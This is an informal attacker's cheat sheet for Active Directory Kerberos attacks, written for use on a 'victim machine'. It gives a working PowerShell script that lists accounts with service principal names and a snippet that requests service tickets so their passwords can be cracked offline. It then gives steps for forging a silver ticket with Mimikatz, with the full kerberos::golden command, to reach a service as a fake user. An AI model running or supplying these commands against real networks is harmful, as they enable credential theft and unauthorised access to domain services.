@@Find SPNa List Powershell Script 

`$search = New-Object DirectoryServices.DirectorySearcher([ADSI]"")
$search.filter = "(servicePrincipalName=*)"

## You can use this to filter for OU's:
## $results = $search.Findall() | ?{ $_.path -like '*OU=whatever,DC=whatever,DC=whatever*' }
$results = $search.Findall()

foreach( $result in $results ) {
	$userEntry = $result.GetDirectoryEntry()
	Write-host "Object Name = " $userEntry.name -backgroundcolor "yellow" -foregroundcolor "black"
	Write-host "DN      =      "  $userEntry.distinguishedName
	Write-host "Object Cat. = "  $userEntry.objectCategory
	Write-host "servicePrincipalNames"

	$i=1
	foreach( $SPN in $userEntry.servicePrincipalName ) {
		Write-host "SPN(" $i ")   =      " $SPN
		$i+=1
	}
	Write-host ""
}`

* Save And Run it on The Victime Machine ( Using on Powershell Env )

@@Service Attack :
   Add-Type -AssemblyName System.IdentityModel
   New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList 'HTTP/x.com'

@@ Silver Ticket  
    => Create TGS using NTLM hash OF SPNa (Brute Force to Get Pass of Ticket Before)
    => we Can use THis Ticket to Access Specific Service

       * No need Privileges To Create this Ticket

     @ requiremnt : 
        1-  service principal name (SPN)

        2- Password OF Service Account (Request Service Ticket using SPN & Brute Force Using kali tools)
           * You Need Convert The Password Found to Format ( NTLM ) 

        3- Domain SID  ( to find it using cmd command : whoami /user )

        4- Fake User 
	 ==> ex: kerberos::golden /user:fakeUser /domain:x.x /sid:x-x-x-x-xxxxxx-x
		x-x /target:x.x /service:x /rc4:x /ptt
                
            # using Mimikatz to run it after Success Your Command yiu can DO :

               mimikatz# misc::cmd 

          ==> check the klist command (cmd ) you can find ticket with Fakeuser you can access This Service 
